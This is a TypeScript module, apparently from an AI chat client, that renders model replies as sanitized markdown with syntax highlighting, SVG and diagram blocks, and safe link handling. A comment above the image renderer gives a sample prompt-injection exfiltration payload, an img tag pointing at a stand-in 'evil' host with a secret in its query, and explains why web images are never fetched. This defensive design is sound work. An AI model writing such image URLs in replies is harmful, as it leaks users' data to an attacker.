import { Marked, type Token, type TokenizerAndRendererExtension } from 'marked'
import DOMPurify from 'dompurify'
import hljs from 'highlight.js/lib/core'
import bash from 'highlight.js/lib/languages/bash'
import c from 'highlight.js/lib/languages/c'
import cpp from 'highlight.js/lib/languages/cpp'
import csharp from 'highlight.js/lib/languages/csharp'
import css from 'highlight.js/lib/languages/css'
import diff from 'highlight.js/lib/languages/diff'
import dockerfile from 'highlight.js/lib/languages/dockerfile'
import dos from 'highlight.js/lib/languages/dos'
import go from 'highlight.js/lib/languages/go'
import ini from 'highlight.js/lib/languages/ini'
import java from 'highlight.js/lib/languages/java'
import javascript from 'highlight.js/lib/languages/javascript'
import json from 'highlight.js/lib/languages/json'
import kotlin from 'highlight.js/lib/languages/kotlin'
import lua from 'highlight.js/lib/languages/lua'
import makefile from 'highlight.js/lib/languages/makefile'
import markdown from 'highlight.js/lib/languages/markdown'
import php from 'highlight.js/lib/languages/php'
import powershell from 'highlight.js/lib/languages/powershell'
import python from 'highlight.js/lib/languages/python'
import ruby from 'highlight.js/lib/languages/ruby'
import rust from 'highlight.js/lib/languages/rust'
import scss from 'highlight.js/lib/languages/scss'
import sql from 'highlight.js/lib/languages/sql'
import swift from 'highlight.js/lib/languages/swift'
import typescript from 'highlight.js/lib/languages/typescript'
import xml from 'highlight.js/lib/languages/xml'
import yaml from 'highlight.js/lib/languages/yaml'
import { i18n, t } from './i18n.svelte'
import { Lru } from './lru'

// Each definition brings its own aliases too (cs, ps1, rb, toml, bat, h, hpp…).
const langs: Record<string, any> = {
  bash, c, cpp, csharp, css, diff, dockerfile, dos, go, ini, java, javascript, json, kotlin, lua, makefile, markdown,
  php, powershell, python, ruby, rust, scss, sql, swift, typescript, xml, yaml,
}
for (const [name, def] of Object.entries(langs)) hljs.registerLanguage(name, def)
hljs.registerAliases(['sh', 'shell', 'zsh', 'console'], { languageName: 'bash' })
hljs.registerAliases(['js', 'jsx', 'mjs'], { languageName: 'javascript' })
hljs.registerAliases(['ts', 'tsx'], { languageName: 'typescript' })
hljs.registerAliases(['html', 'svg'], { languageName: 'xml' })
hljs.registerAliases(['yml'], { languageName: 'yaml' })
hljs.registerAliases(['py'], { languageName: 'python' })
hljs.registerAliases(['rs'], { languageName: 'rust' })
hljs.registerAliases(['kt'], { languageName: 'kotlin' })
hljs.registerAliases(['patch'], { languageName: 'diff' })
hljs.registerAliases(['vue', 'svelte', 'xaml', 'csproj', 'props', 'targets', 'resx'], { languageName: 'xml' })
// Oracle PL/SQL sources: package spec and body, procedure, function, trigger, type.
hljs.registerAliases(['pks', 'pkb', 'pls', 'plsql', 'prc', 'fnc', 'trg', 'tps', 'tpb'], { languageName: 'sql' })

// Files known by name rather than by extension.
const byName: Record<string, string> = { dockerfile: 'dockerfile', makefile: 'makefile', gnumakefile: 'makefile' }

/** The highlight.js language for a file path, or undefined when none fits. */
export function langForPath(path?: string): string | undefined {
  const base = (path ?? '').split(/[\\/]/).pop()!.toLowerCase()
  if (byName[base]) return byName[base]
  const dot = base.lastIndexOf('.')
  const ext = dot >= 0 ? base.slice(dot + 1) : ''
  return ext && hljs.getLanguage(ext) ? ext : undefined
}

function escapeHtml(s: string): string {
  return s.replace(/[&<>"']/g, (ch) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[ch]!)
}

export function highlight(code: string, lang?: string): string {
  const l = (lang ?? '').trim().split(/\s+/)[0].toLowerCase()
  if (l && hljs.getLanguage(l)) {
    try {
      return hljs.highlight(code, { language: l, ignoreIllegals: true }).value
    } catch {
      /* fall through */
    }
  }
  return escapeHtml(code)
}

/**
 * Highlights code as a whole, so strings and comments spanning lines stay
 * right, and returns the HTML of each line: a span open at a line break is
 * closed at its end and reopened on the next.
 */
export function highlightLines(code: string, lang?: string): string[] {
  const html = highlight(code, lang)
  const lines: string[] = []
  const open: string[] = []
  const tag = /<span[^>]*>|<\/span>|\n/g
  let line = ''
  let last = 0
  for (let m = tag.exec(html); m; m = tag.exec(html)) {
    line += html.slice(last, m.index)
    last = tag.lastIndex
    if (m[0] === '\n') {
      lines.push(line + '</span>'.repeat(open.length))
      line = open.join('')
    } else {
      if (m[0] === '</span>') open.pop()
      else open.push(m[0])
      line += m[0]
    }
  }
  lines.push(line + html.slice(last) + '</span>'.repeat(open.length))
  return lines
}

/**
 * The SVG document in a code block: one labelled svg, or xml/html whose root
 * is an svg element. Undefined for any other block.
 */
export function svgSource(text: string, lang: string): string | undefined {
  const l = lang.toLowerCase()
  if (l === 'svg') return text
  if ((l === 'xml' || l === 'html') && /^\s*(?:<\?xml[^>]*>\s*)?(?:<!--[\s\S]*?-->\s*)*<svg[\s>]/i.test(text)) return text
  return undefined
}

/**
 * An SVG as an image URL. Loaded as an image, the browser runs none of its
 * scripts and fetches nothing it links to, so an SVG the model wrote is safe
 * to show.
 */
export function svgDataUrl(source: string): string {
  return 'data:image/svg+xml;charset=utf-8,' + encodeURIComponent(source)
}

// The colours omp tells the model to draw with (var(--fg), --c1…--c6, …),
// set to pipa's theme. An SVG loaded as an image sees none of the page's CSS.
const svgTheme =
  ':root{--fg:#e8e8e8;--muted:#a8a8a8;--border:#2d2d2d;--surface:#1f1f1f;--accent:#ff7a3d;' +
  '--success:#7fd18b;--warning:#e8b84f;--error:#ef6b5b;' +
  '--c1:#5fb0f0;--c2:#7fd18b;--c3:#f2a65a;--c4:#c792ea;--c5:#3fb8a9;--c6:#ef6b5b;color:var(--fg)}'

/**
 * The SVG with the theme colours defined, when it draws with them (var(--…)
 * or currentColor); undefined for one drawn with colours of its own.
 */
export function themedSvg(source: string): string | undefined {
  if (!/var\(\s*--|currentColor/i.test(source)) return undefined
  const open = /<svg\b[^>]*>/i.exec(source)
  if (!open) return undefined
  const at = open.index + open[0].length
  return `${source.slice(0, at)}<style>${svgTheme}</style>${source.slice(at)}`
}

/** An image a reply shows with <img src="...">, as omp lets the model write it. */
export interface InlineImage {
  src: string
  alt: string
  /** A CSS width or height (128, 50%, 20em), when given. */
  width?: string
  height?: string
}

const imgTag = /^\s*<img\b((?:[^>"']|"[^"]*"|'[^']*')*?)\s*\/?>\s*$/i
const attr = /([a-z][\w-]*)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'>]+))/gi
const cssSize = /^\d+(?:\.\d+)?(?:px|%|vw|vh|ch|em|rem)?$/

/** The image of raw HTML that is one <img> tag and nothing else; undefined for any other HTML. */
export function inlineImage(html: string): InlineImage | undefined {
  const tag = imgTag.exec(html)
  if (!tag) return undefined
  const attrs: Record<string, string> = {}
  for (const m of tag[1].matchAll(attr)) attrs[m[1].toLowerCase()] = unescapeHtml(m[2] ?? m[3] ?? m[4])
  const src = attrs.src?.trim()
  if (!src) return undefined
  const size = (v: string | undefined) => (v != null && cssSize.test(v.trim()) ? v.trim() : undefined)
  return { src, alt: attrs.alt ?? '', width: size(attrs.width), height: size(attrs.height) }
}

function unescapeHtml(s: string): string {
  return s.replace(/&(amp|lt|gt|quot|#39|apos);/g, (_, e: string) => ({ amp: '&', lt: '<', gt: '>', quot: '"', '#39': "'", apos: "'" })[e]!)
}

/**
 * data: images load as they are; a file of the conversation (a path, file:) waits in
 * data-src until the Markdown component reads it. A web image is never fetched: the
 * URL could carry data out (a prompt injection writes <img src="https://evil/?d=secret">),
 * so it shows as a link the user opens in the browser if they choose. The page's CSP
 * (img-src) blocks it too.
 */
function inlineImageHtml(img: InlineImage): string {
  if (/^https?:/i.test(img.src)) {
    const label = t('message.remoteImage', { alt: img.alt || img.src })
    return `<a class="remote-img" href="${escapeHtml(img.src)}" title="${escapeHtml(img.src)}">${escapeHtml(label)}</a>`
  }
  // A bare number is pixels, as in the HTML attribute.
  const css = (prop: string, v: string | undefined) => (v ? `${prop}:${v}${/\d$/.test(v) ? 'px' : ''};` : '')
  const style = css('width', img.width) + css('height', img.height)
  return (
    `<img class="inline-img" alt="${escapeHtml(img.alt)}" title="${escapeHtml(img.alt)}"` +
    (style ? ` style="${style}"` : '') +
    (/^data:image\//i.test(img.src) ? ` src="${escapeHtml(img.src)}">` : ` data-src="${escapeHtml(img.src)}">`)
  )
}

/** SVG sources that loaded as images: a reply re-rendered while streaming shows them at once. */
export const loadedSvgs = new Set<string>()

const callouts = ['note', 'tip', 'important', 'warning', 'caution', 'insight']

interface DirectiveToken {
  type: 'directive'
  raw: string
  kind: string
  title: Token[]
  tokens: Token[]
}

/**
 * Container blocks omp lets the model write: ':::name Title' … ':::', nested by giving the
 * outer fence more colons. Callouts (note, warning…) and details have their own look; the
 * rest (tabs, columns, cards, steps, stats, tree) are titled boxes styled by name. One not
 * closed yet, while streaming, runs to the end of the text.
 */
const directive: TokenizerAndRendererExtension = {
  name: 'directive',
  level: 'block',
  start: (src) => /^:{3,}[a-z]/im.exec(src)?.index,
  tokenizer(src) {
    const m = /^(:{3,})([a-z][\w-]*)[ \t]*([^\n]*)(?:\n([\s\S]*?))?(?:\n\1(?!:)[ \t]*(?=\n|$)|$)/i.exec(src)
    if (!m) return undefined
    const token: DirectiveToken = { type: 'directive', raw: m[0], kind: m[2].toLowerCase(), title: [], tokens: [] }
    this.lexer.inline(m[3].trim(), token.title)
    this.lexer.blockTokens(m[4] ?? '', token.tokens)
    return token
  },
  renderer(tok) {
    const { kind, title, tokens } = tok as unknown as DirectiveToken
    const body = this.parser.parse(tokens)
    const head = title.length ? this.parser.parseInline(title) : ''
    if (callouts.includes(kind)) {
      return `<div class="callout ${kind}"><div class="callout-title">${head || t(`md.${kind}` as 'md.note')}</div>${body}</div>`
    }
    if (kind === 'details') return `<details class="fold"><summary>${head || t('md.details')}</summary>${body}</details>`
    return `<div class="block ${kind}">${head ? `<div class="block-title">${head}</div>` : ''}${body}</div>`
  },
}

const md = new Marked({
  gfm: true,
  breaks: false,
  extensions: [directive],
  renderer: {
    // Raw HTML from the model is shown as text, never rendered; a lone <img> tag is the one exception.
    html({ text }) {
      const img = inlineImage(text)
      return img ? inlineImageHtml(img) : escapeHtml(text)
    },
    // ![alt](src): the same rules as <img>, so a web image is a link and a file is read from disk.
    image({ href, text }) {
      return inlineImageHtml({ src: href, alt: text })
    },
    code({ text, lang }) {
      const label = (lang ?? '').trim().split(/\s+/)[0]
      // Drawn by drawDiagrams once on screen; until then, or if it does not parse, the source shows.
      if (label.toLowerCase() === 'mermaid') {
        return (
          `<div class="code drawing" data-mermaid><div class="code-head"><span>mermaid</span><span class="actions">` +
          `<button class="toggle" data-toggle>${t('message.showSource')}</button>` +
          `<button class="copy" data-copy>${t('message.copy')}</button></span></div>` +
          `<pre><code>${escapeHtml(text)}</code></pre><div class="diagram"></div></div>`
        )
      }
      // The source shows until the image loads; one that does not (broken, still streaming) stays code.
      const svg = svgSource(text, label)
      if (svg != null) {
        const themed = themedSvg(svg)
        return (
          `<div class="code drawing${loadedSvgs.has(svg) ? ' drawn' : ''}${themed != null ? ' themed' : ''}" data-svg><div class="code-head"><span>${escapeHtml(label)}</span><span class="actions">` +
          `<button class="toggle" data-toggle>${t('message.showSource')}</button>` +
          `<button class="copy" data-copy>${t('message.copy')}</button></span></div>` +
          `<pre><code class="hljs">${highlight(text, 'xml')}</code></pre>` +
          `<div class="diagram"><img alt="${escapeHtml(t('message.svgImage'))}" src="${svgDataUrl(themed ?? svg)}"></div></div>`
        )
      }
      return (
        `<div class="code"><div class="code-head"><span>${escapeHtml(label || t('message.plainText'))}</span>` +
        `<button class="copy" data-copy>${t('message.copy')}</button></div>` +
        `<pre><code class="hljs">${highlight(text, label)}</code></pre></div>`
      )
    },
  },
})

/**
 * The text a reply shows, without its markdown: what search looks in. Blocks
 * end with a line break; images, which show no text, are left out.
 */
export function markdownText(src: string): string {
  const out: string[] = []
  const walk = (tokens: Token[]) => {
    for (const tok of tokens) {
      const any = tok as Token & { tokens?: Token[]; title?: Token[]; text?: string }
      if (tok.type === 'image' || tok.type === 'space') continue
      if (tok.type === 'list') {
        for (const item of tok.items) {
          walk(item.tokens)
          out.push('\n')
        }
      } else if (tok.type === 'table') {
        for (const cell of tok.header) walk(cell.tokens)
        for (const row of tok.rows) for (const cell of row) walk(cell.tokens)
      } else if (any.tokens?.length || any.title?.length) {
        if (any.title) walk(any.title)
        walk(any.tokens ?? [])
      } else if (typeof any.text === 'string') out.push(any.text)
      if (tok.type === 'paragraph' || tok.type === 'heading' || tok.type === 'code') out.push('\n')
    }
  }
  walk(md.lexer(src))
  return out.join('')
}

/** The reply as HTML, before sanitizing. */
export function markdownHtml(src: string): string {
  return md.parse(src, { async: false }) as string
}

// Enough for every reply of a long conversation, so scrolling back renders none twice.
const cache = new Lru<string, string>(3000)

export function renderMarkdown(src: string): string {
  // The code block header is translated, so a language switch needs new HTML.
  const key = `${i18n.locale}\0${src}`
  const hit = cache.get(key)
  if (hit != null) return hit
  const html = DOMPurify.sanitize(markdownHtml(src), {
    ADD_ATTR: ['data-copy', 'data-mermaid', 'data-svg', 'data-toggle', 'data-src'],
    ALLOWED_URI_REGEXP: allowedUri,
  })
  cache.set(key, html)
  return html
}

// DOMPurify's default list plus file: URLs and Windows drive paths (C:\x),
// which it would read as an unknown scheme and drop.
const allowedUri =
  /^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp|matrix|file):|[a-z]:[\\/]|[^a-z]|[a-z+.\-]+(?:[^a-z+.\-:]|$))/i

/**
 * Context key for the conversation a reply belongs to: its folder, which
 * relative file links resolve against, and where to report a link that
 * cannot open.
 */
export const conversationLinks = Symbol('conversationLinks')
export interface ConversationLinks {
  cwd(): string
  fail(message: string): void
  /** Opens a file of the conversation (lib/open.ts). */
  open(path: string, at: { line?: number; col?: number }, e?: MouseEvent | KeyboardEvent): void
  /** Which of these paths are files, relative to the folder or absolute. */
  existing(paths: string[]): Promise<Set<string>>
}

/** Where links in a reply lead: web pages, or files of the conversation. */
export interface LinkTarget {
  openUrl(url: string): void
  /** A local file link as written: relative to the conversation folder, absolute or file:. */
  openPath(href: string): void
  /** A file named in inline code, at its line. */
  openFile?(path: string, line: number | undefined, col: number | undefined, e: MouseEvent): void
}

/** Handles clicks on copy buttons and links inside rendered markdown. */
export function markdownClick(ev: MouseEvent, links: LinkTarget) {
  const target = ev.target as HTMLElement
  const copy = target.closest('[data-copy]')
  if (copy) {
    const code = copy.closest('.code')?.querySelector('code')?.textContent ?? ''
    void navigator.clipboard.writeText(code)
    copy.textContent = t('message.copied')
    setTimeout(() => (copy.textContent = t('message.copy')), 1200)
    ev.preventDefault()
    return
  }
  const toggle = target.closest('[data-toggle]')
  if (toggle) {
    const block = toggle.closest('.code')
    const showing = block?.classList.toggle('source')
    toggle.textContent = t(showing ? (block?.hasAttribute('data-svg') ? 'message.showImage' : 'message.showDiagram') : 'message.showSource')
    ev.preventDefault()
    return
  }
  const named = target.closest<HTMLElement>('code[data-path]')
  if (named && links.openFile) {
    const n = (v?: string) => (v ? Number(v) : undefined)
    links.openFile(named.dataset.path!, n(named.dataset.line), n(named.dataset.col), ev)
    ev.preventDefault()
    return
  }
  // A link in a diagram label is the model's text, not a place to go.
  if (target.closest('.diagram')) {
    ev.preventDefault()
    return
  }
  const a = target.closest('a') as HTMLAnchorElement | null
  if (!a) return
  ev.preventDefault()
  // a.href resolves a relative link against the app's own page; the
  // attribute keeps what the reply wrote.
  const href = a.getAttribute('href')?.trim() ?? ''
  if (/^https?:/i.test(href)) links.openUrl(href)
  else if (/^(?:file:|[a-z]:[\\/])/i.test(href) || (href && !href.startsWith('#') && !/^[a-z][a-z0-9+.-]*:/i.test(href))) {
    links.openPath(href)
  }
}
